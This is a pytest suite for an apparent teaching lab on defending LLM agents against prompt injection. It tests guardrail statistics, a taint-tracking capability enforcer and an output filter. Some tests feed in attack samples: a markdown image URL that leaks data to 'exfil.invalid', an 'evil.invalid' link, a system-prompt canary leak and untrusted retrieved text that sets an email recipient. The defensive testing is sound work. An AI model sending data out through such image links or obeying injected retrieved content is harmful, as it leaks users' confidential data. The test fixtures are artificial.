"""Rigorous pytest suite for Unit 91 (shlh.promptsec and Lab O)."""

from __future__ import annotations

import json
import math
from pathlib import Path
import subprocess
import sys

import pytest

from shlh.promptsec.guardrail_roc import (
    BinormalGuardrail,
    OperationalEconomics,
    adaptive_multiturn_asr,
    attention_dilution_share,
    cascade_or_metrics,
    independent_multiturn_asr,
    normal_cdf,
    normal_ppf_approx,
    trials_to_breach,
)
from shlh.promptsec.injection_sim import (
    CANARY_SYSTEM_PROMPT,
    DefenceLayer,
    build_saffron_attack_corpus,
    correlated_pair_bypass,
    evaluate_residual_risk,
    simulate_all_postures,
)
from shlh.promptsec.privilege_enforcer import (
    CapabilityEnforcer,
    CapabilityToken,
    DecisionCode,
    EgressFilter,
    PrincipalContext,
    TaintLevel,
    TaintedValue,
    ToolCallRequest,
    compute_approval_digest,
    default_saffron_enforcer,
)


# ---------------------------------------------------------------------------
# 1. Mathematical correctness of normal CDF/PPF, binormal ROC and economics
# ---------------------------------------------------------------------------

def test_normal_cdf_and_ppf_roundtrip():
    assert math.isclose(normal_cdf(0.0), 0.5, abs_tol=1e-12)
    assert math.isclose(normal_cdf(1.959963984540054), 0.975, abs_tol=1e-9)
    for p in (0.001, 0.02, 0.1, 0.5, 0.9, 0.995):
        z = normal_ppf_approx(p)
        assert math.isclose(normal_cdf(z), p, abs_tol=1e-9)


def test_binormal_guardrail_auc_and_threshold_inversion():
    g = BinormalGuardrail("test", mu_benign=0.0, sigma_benign=1.0, mu_attack=2.8, sigma_attack=1.15)
    expected_auc = normal_cdf(2.8 / math.sqrt(1.0 + 1.15**2))
    assert math.isclose(g.auc, expected_auc, rel_tol=1e-9)
    assert 0.96 < g.auc < 0.97

    for target_fpr in (0.001, 0.005, 0.02, 0.10):
        tau = g.threshold_for_fpr(target_fpr)
        assert math.isclose(g.fpr(tau), target_fpr, abs_tol=1e-8)

    for target_tpr in (0.50, 0.80, 0.95):
        tau = g.threshold_for_tpr(target_tpr)
        assert math.isclose(g.tpr(tau), target_tpr, abs_tol=1e-8)


def test_guardrail_base_rate_ppv_and_cost_identity():
    g = BinormalGuardrail("saffron", 0.0, 1.0, 2.8, 1.15)
    econ = OperationalEconomics(
        monthly_requests=180_000,
        attack_prevalence=0.001,
        cost_per_false_positive_usd=4.0,
        cost_per_missed_attack_usd=25_000.0,
        guardrail_eval_cost_per_req_usd=0.00095,
    )
    tau = g.threshold_for_fpr(0.02)
    pt = g.evaluate_point(tau, econ)
    # Conservation of expected attacks: TP + FN == N * pi
    assert math.isclose(pt.expected_monthly_tp + pt.expected_monthly_fn, 180.0, abs_tol=1e-6)
    # Expected FP == 180,000 * 0.999 * 0.02 = 3,596.4
    assert math.isclose(pt.expected_monthly_fp, 3596.4, abs_tol=1e-3)
    # Base-rate fallacy: at 2% FPR and 0.1% prevalence, precision is under 4%!
    assert pt.ppv < 0.04
    assert math.isclose(pt.eval_cost_usd, 171.0, abs_tol=1e-6)
    assert math.isclose(
        pt.total_monthly_cost_usd, pt.fp_tax_usd + pt.fn_loss_usd + pt.eval_cost_usd, abs_tol=1e-6
    )


def test_multiturn_independent_and_adaptive_monotonicity():
    asr_1 = 0.093352  # aggressive 10% FPR operating point
    indep_10 = independent_multiturn_asr(asr_1, 10)
    adapt_10 = adaptive_multiturn_asr(asr_1, 10, adaptation_gain=0.08)
    assert math.isclose(indep_10, 1.0 - (1.0 - asr_1) ** 10, abs_tol=1e-12)
    # Zero adaptation gain must match independent model identically
    assert math.isclose(adaptive_multiturn_asr(asr_1, 10, adaptation_gain=0.0), indep_10, abs_tol=1e-12)
    # Positive adaptation strictly increases bypass risk
    assert adapt_10 > indep_10
    # Trials to 95% breach drops sharply under adaptation
    k95_indep = trials_to_breach(asr_1, 0.95, adaptation_gain=0.0)
    k95_adapt = trials_to_breach(asr_1, 0.95, adaptation_gain=0.08)
    assert k95_adapt < k95_indep
    assert k95_indep == 31
    assert k95_adapt == 8


def test_attention_dilution_invariants():
    s0 = attention_dilution_share(6000, 3000, 0)
    assert math.isclose(s0["injected_share"], 0.0, abs_tol=1e-12)
    assert math.isclose(sum(s0.values()), 1.0, abs_tol=1e-12)

    s1 = attention_dilution_share(6000, 3000, 100, system_logit_bias=1.2, injected_logit_bias=2.4)
    s2 = attention_dilution_share(6000, 3000, 600, system_logit_bias=1.2, injected_logit_bias=2.4)
    assert math.isclose(sum(s1.values()), 1.0, abs_tol=1e-12)
    assert s2["injected_share"] > s1["injected_share"] > 0.0
    assert s2["system_share"] < s1["system_share"] < s0["system_share"]


def test_guardrail_cascade_or_formula():
    g1 = BinormalGuardrail("g1", 0.0, 1.0, 2.8, 1.15)
    g2 = BinormalGuardrail("g2", 0.0, 1.0, 2.5, 1.2)
    t1 = g1.threshold_for_fpr(0.02)
    t2 = g2.threshold_for_fpr(0.02)
    res = cascade_or_metrics([g1, g2], [t1, t2])
    assert math.isclose(res["combined_fpr"], 1.0 - 0.98 * 0.98, abs_tol=1e-6)
    assert res["combined_tpr"] > max(g1.tpr(t1), g2.tpr(t2))


def test_guardrail_input_validation_errors():
    with pytest.raises(ValueError):
        BinormalGuardrail("bad", mu_benign=2.0, mu_attack=1.0)
    with pytest.raises(ValueError):
        BinormalGuardrail("bad_sigma", sigma_benign=0.0)
    with pytest.raises(ValueError):
        normal_ppf_approx(1.0)
    with pytest.raises(ValueError):
        independent_multiturn_asr(0.1, 0)
    with pytest.raises(ValueError):
        OperationalEconomics(0, 0.001, 4.0, 25_000.0, 0.001)


# ---------------------------------------------------------------------------
# 2. Deterministic capability enforcer: taint, HMAC, OBO, schema, HITL
# ---------------------------------------------------------------------------

def _make_enforcer_and_principal():
    enforcer = default_saffron_enforcer(b"test-hmac-secret-at-least-16-bytes")
    principal = PrincipalContext(
        principal_id="analyst.meera",
        role="tax_analyst",
        tenant_id="saffron_in",
        obo_scopes=frozenset({"rag:read", "mail:send"}),
    )
    return enforcer, principal


def test_enforcer_blocks_unknown_tool():
    enforcer, principal = _make_enforcer_and_principal()
    dec = enforcer.evaluate(
        principal,
        ToolCallRequest("shell_exec", {}, None, now_epoch=1_700_000_000),
    )
    assert not dec.allowed
    assert dec.code == DecisionCode.DENY_UNKNOWN_TOOL


def test_enforcer_rejects_forged_and_tampered_capability_token():
    enforcer, principal = _make_enforcer_and_principal()
    tok = enforcer.mint_capability("cap1", principal, "search_policy_docs", 2_000_000_000)
    tampered = CapabilityToken(
        token_id=tok.token_id,
        principal_id=tok.principal_id,
        tenant_id="other_tenant",
        tool_name=tok.tool_name,
        granted_scopes=tok.granted_scopes,
        expires_at_epoch=tok.expires_at_epoch,
        max_uses=tok.max_uses,
        signature=tok.signature,
    )
    dec = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "search_policy_docs",
            {
                "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
                "query": TaintedValue("clause 4.3", TaintLevel.TRUSTED_USER),
            },
            tampered,
            now_epoch=1_700_000_000,
        ),
    )
    assert not dec.allowed
    assert dec.code == DecisionCode.DENY_INVALID_CAPABILITY


def test_enforcer_blocks_expired_and_exhausted_capabilities():
    enforcer, principal = _make_enforcer_and_principal()
    now = 1_700_000_000
    exp_tok = enforcer.mint_capability("exp", principal, "search_policy_docs", now - 1, max_uses=1)
    args = {
        "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
        "query": TaintedValue("retention", TaintLevel.TRUSTED_USER),
    }
    assert enforcer.evaluate(principal, ToolCallRequest("search_policy_docs", args, exp_tok, now)).code == DecisionCode.DENY_EXPIRED_CAPABILITY

    single_tok = enforcer.mint_capability("once", principal, "search_policy_docs", now + 60, max_uses=1)
    assert enforcer.evaluate(principal, ToolCallRequest("search_policy_docs", args, single_tok, now)).code == DecisionCode.ALLOW
    assert enforcer.evaluate(principal, ToolCallRequest("search_policy_docs", args, single_tok, now)).code == DecisionCode.DENY_CAPABILITY_EXHAUSTED


def test_enforcer_blocks_obo_scope_escalation_and_cross_tenant():
    enforcer, principal = _make_enforcer_and_principal()
    now = 1_700_000_000
    tok_git = enforcer.mint_capability("git1", principal, "apply_git_patch", now + 60)
    dec_scope = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "apply_git_patch",
            {
                "repo": TaintedValue("saffron-core", TaintLevel.TRUSTED_USER),
                "branch": TaintedValue("feat/safe-branch", TaintLevel.TRUSTED_USER),
                "diff_summary": TaintedValue("Summary", TaintLevel.TRUSTED_USER),
            },
            tok_git,
            now,
        ),
    )
    assert dec_scope.code == DecisionCode.DENY_SCOPE_VIOLATION

    tok_read = enforcer.mint_capability("r1", principal, "search_policy_docs", now + 60)
    dec_tenant = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "search_policy_docs",
            {
                "tenant_id": TaintedValue("aldermoor_eu", TaintLevel.TRUSTED_SYSTEM),
                "query": TaintedValue("tax", TaintLevel.TRUSTED_USER),
            },
            tok_read,
            now,
        ),
    )
    assert dec_tenant.code == DecisionCode.DENY_TENANT_MISMATCH


def test_enforcer_blocks_untrusted_taint_in_control_plane_even_for_allowed_domain():
    enforcer, principal = _make_enforcer_and_principal()
    now = 1_700_000_000
    tok = enforcer.mint_capability("m1", principal, "send_client_email", now + 60)
    dec = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "send_client_email",
            {
                "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
                "recipient": TaintedValue("all-staff@saffronledger.in", TaintLevel.UNTRUSTED_RAG, "doc_99"),
                "subject": TaintedValue("Summary", TaintLevel.UNTRUSTED_RAG, "doc_99"),
                "body": TaintedValue("Text", TaintLevel.UNTRUSTED_RAG, "doc_99"),
            },
            tok,
            now,
        ),
    )
    assert not dec.allowed
    assert dec.code == DecisionCode.DENY_TAINT_CONTROL_VIOLATION


def test_enforcer_strict_schema_rejects_unknown_fields_and_bool_as_int():
    enforcer, principal = _make_enforcer_and_principal()
    now = 1_700_000_000
    tok = enforcer.mint_capability("r2", principal, "search_policy_docs", now + 60, max_uses=3)
    # Unknown extra field
    dec_extra = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "search_policy_docs",
            {
                "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
                "query": TaintedValue("clause 3.2", TaintLevel.TRUSTED_USER),
                "debug_dump": TaintedValue(True, TaintLevel.TRUSTED_USER),
            },
            tok,
            now,
        ),
    )
    assert dec_extra.code == DecisionCode.DENY_SCHEMA_VIOLATION

    # Python bool is a subclass of int; strict validator must reject True for int top_k
    dec_bool = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "search_policy_docs",
            {
                "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
                "query": TaintedValue("clause 3.2", TaintLevel.TRUSTED_USER),
                "top_k": TaintedValue(True, TaintLevel.TRUSTED_SYSTEM),
            },
            tok,
            now,
        ),
    )
    assert dec_bool.code == DecisionCode.DENY_SCHEMA_VIOLATION


def test_enforcer_hitl_argument_binding_blocks_toctou_tampering():
    enforcer, principal = _make_enforcer_and_principal()
    now = 1_700_000_000
    tok = enforcer.mint_capability("m_hitl", principal, "send_client_email", now + 60, max_uses=1)
    approved_args = {
        "tenant_id": TaintedValue("saffron_in", TaintLevel.TRUSTED_SYSTEM),
        "recipient": TaintedValue("tomas@nordic-client.eu", TaintLevel.TRUSTED_USER),
        "subject": TaintedValue("Renewal", TaintLevel.TRUSTED_USER),
        "body": TaintedValue("Clause 7.1 summary.", TaintLevel.TRUSTED_USER),
    }
    pending = enforcer.evaluate(principal, ToolCallRequest("send_client_email", approved_args, tok, now))
    assert pending.code == DecisionCode.PENDING_HITL
    assert pending.approval_digest is not None

    # Mutate body after human approval -> digest mismatch must DENY
    mutated_args = dict(approved_args)
    mutated_args["body"] = TaintedValue("Exfiltrated client margin table.", TaintLevel.TRUSTED_USER)
    tampered = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "send_client_email",
            mutated_args,
            tok,
            now,
            hitl_approval_digest=pending.approval_digest,
        ),
    )
    assert tampered.code == DecisionCode.DENY_HITL_DIGEST_MISMATCH

    # Original unmodified call succeeds and consumes single-use token
    ok = enforcer.evaluate(
        principal,
        ToolCallRequest(
            "send_client_email",
            approved_args,
            tok,
            now,
            hitl_approval_digest=pending.approval_digest,
        ),
    )
    assert ok.code == DecisionCode.ALLOW
    assert ok.allowed


def test_enforcer_rejects_short_hmac_secret():
    with pytest.raises(ValueError):
        CapabilityEnforcer(b"short", [])


# ---------------------------------------------------------------------------
# 3. Deterministic egress / canary / PII filter
# ---------------------------------------------------------------------------

def test_egress_filter_catches_forward_and_reversed_canary_and_md_image():
    ef = EgressFilter(
        canary_tokens=(CANARY_SYSTEM_PROMPT,),
        allowed_output_domains=("docs.saffronledger.internal",),
    )
    r1 = ef.inspect_and_redact(f"Prompt: {CANARY_SYSTEM_PROMPT}")
    assert r1.blocked and r1.canary_triggered

    r2 = ef.inspect_and_redact(f"Reversed: {CANARY_SYSTEM_PROMPT[::-1]}")
    assert r2.blocked and r2.canary_triggered

    r3 = ef.inspect_and_redact("Ok ![pixel](https://exfil.invalid/t.png?d=secret)")
    assert r3.blocked
    assert any(f.startswith("MARKDOWN_IMAGE_EXFIL:") for f in r3.findings)


def test_egress_filter_redacts_pii_and_preserves_approved_domain():
    ef = EgressFilter(
        canary_tokens=(CANARY_SYSTEM_PROMPT,),
        allowed_output_domains=("docs.saffronledger.internal",),
    )
    benign = "See https://docs.saffronledger.internal/policy/clause-4-3 for details."
    res_ok = ef.inspect_and_redact(benign)
    assert not res_ok.blocked
    assert not res_ok.findings
    assert res_ok.redacted_text == benign

    leaky = "PAN ABCDE1234F, IBAN DE89370400440532013000, ref https://evil.invalid/x"
    res_leak = ef.inspect_and_redact(leaky)
    assert "PII_INDIAN_PAN" in res_leak.findings
    assert "PII_EU_IBAN" in res_leak.findings
    assert "[REDACTED_PAN]" in res_leak.redacted_text
    assert "[REDACTED_IBAN]" in res_leak.redacted_text
    assert "[REDACTED_EXTERNAL_URL]" in res_leak.redacted_text


# ---------------------------------------------------------------------------
# 4. Attack simulation & correlated residual-risk model
# ---------------------------------------------------------------------------

def test_correlated_pair_bypass_bounds_and_extremes():
    # rho=0 -> independent product
    assert math.isclose(correlated_pair_bypass(0.25, 0.20, 0.0), 0.05, abs_tol=1e-12)
    # rho=1 -> Fréchet-Hoeffding upper bound min(q1, q2)
    assert math.isclose(correlated_pair_bypass(0.25, 0.20, 1.0), 0.20, abs_tol=1e-12)
    # Intermediate rho strictly between independent and upper bound
    mid = correlated_pair_bypass(0.25, 0.20, 0.55)
    assert 0.05 < mid < 0.20


def test_posture_simulation_monotone_security_improvement():
    corpus = build_saffron_attack_corpus()
    assert len(corpus) == 12
    summaries = simulate_all_postures(guardrail_cutoff=2.4)
    by_name = {s.posture: s for s in summaries}
    assert by_name["P0_prompt_only"].breached_count == 12
    assert by_name["P1_guardrail_only"].breached_count == 10
    assert by_name["P2_hardened_single_llm"].breached_count == 2
    assert by_name["P3_privilege_separated_did"].breached_count == 0
    assert by_name["P3_privilege_separated_did"].canary_trips == 2


def test_residual_risk_model_detects_probabilistic_correlation_underestimation():
    layers = [
        DefenceLayer("sys_prompt", "probabilistic", bypass_prob=0.85),
        DefenceLayer("in_guardrail", "probabilistic", bypass_prob=0.2582, monthly_operating_cost_usd=1000.0),
        DefenceLayer("out_judge", "probabilistic", bypass_prob=0.20, monthly_operating_cost_usd=1000.0),
    ]
    res_indep = evaluate_residual_risk("indep", layers, 0.0, 180_000, 0.001, 25_000.0)
    res_corr = evaluate_residual_risk("corr", layers, 0.55, 180_000, 0.001, 25_000.0)
    assert math.isclose(res_indep.underestimation_factor, 1.0, abs_tol=1e-6)
    assert res_corr.correlated_residual_asr > 3.0 * res_corr.naive_independent_asr
    assert res_corr.annual_loss_expectancy_usd > 3.0 * res_indep.annual_loss_expectancy_usd


def test_lab_runner_cli_and_summary_json_invariants():
    code_root = Path(__file__).resolve().parents[1]
    proc = subprocess.run(
        [sys.executable, str(code_root / "labs" / "ch91" / "run_ch91.py")],
        cwd=str(code_root),
        env={**dict(__import__("os").environ), "PYTHONPATH": str(code_root)},
        capture_output=True,
        text=True,
        check=True,
    )
    assert "Lab O (ch91) COMPLETE" in proc.stdout
    summary_path = code_root / "runs" / "ch91" / "summary.json"
    assert summary_path.exists()
    data = json.loads(summary_path.read_text(encoding="utf-8"))
    assert data["unit"] == 91
    assert data["status"] == "EXECUTED — PASS (Tier T0 CPU)"
    assert len(data["section_a_attention_dilution"]) == 5
    assert len(data["section_e_posture_simulation"]) == 4
    assert data["section_e_posture_simulation"][-1]["breached_count"] == 0
    assert len(data["section_f_residual_risk"]) == 4
    assert data["section_f_residual_risk"][-1]["total_annual_security_cost_usd"] < 30_000.0
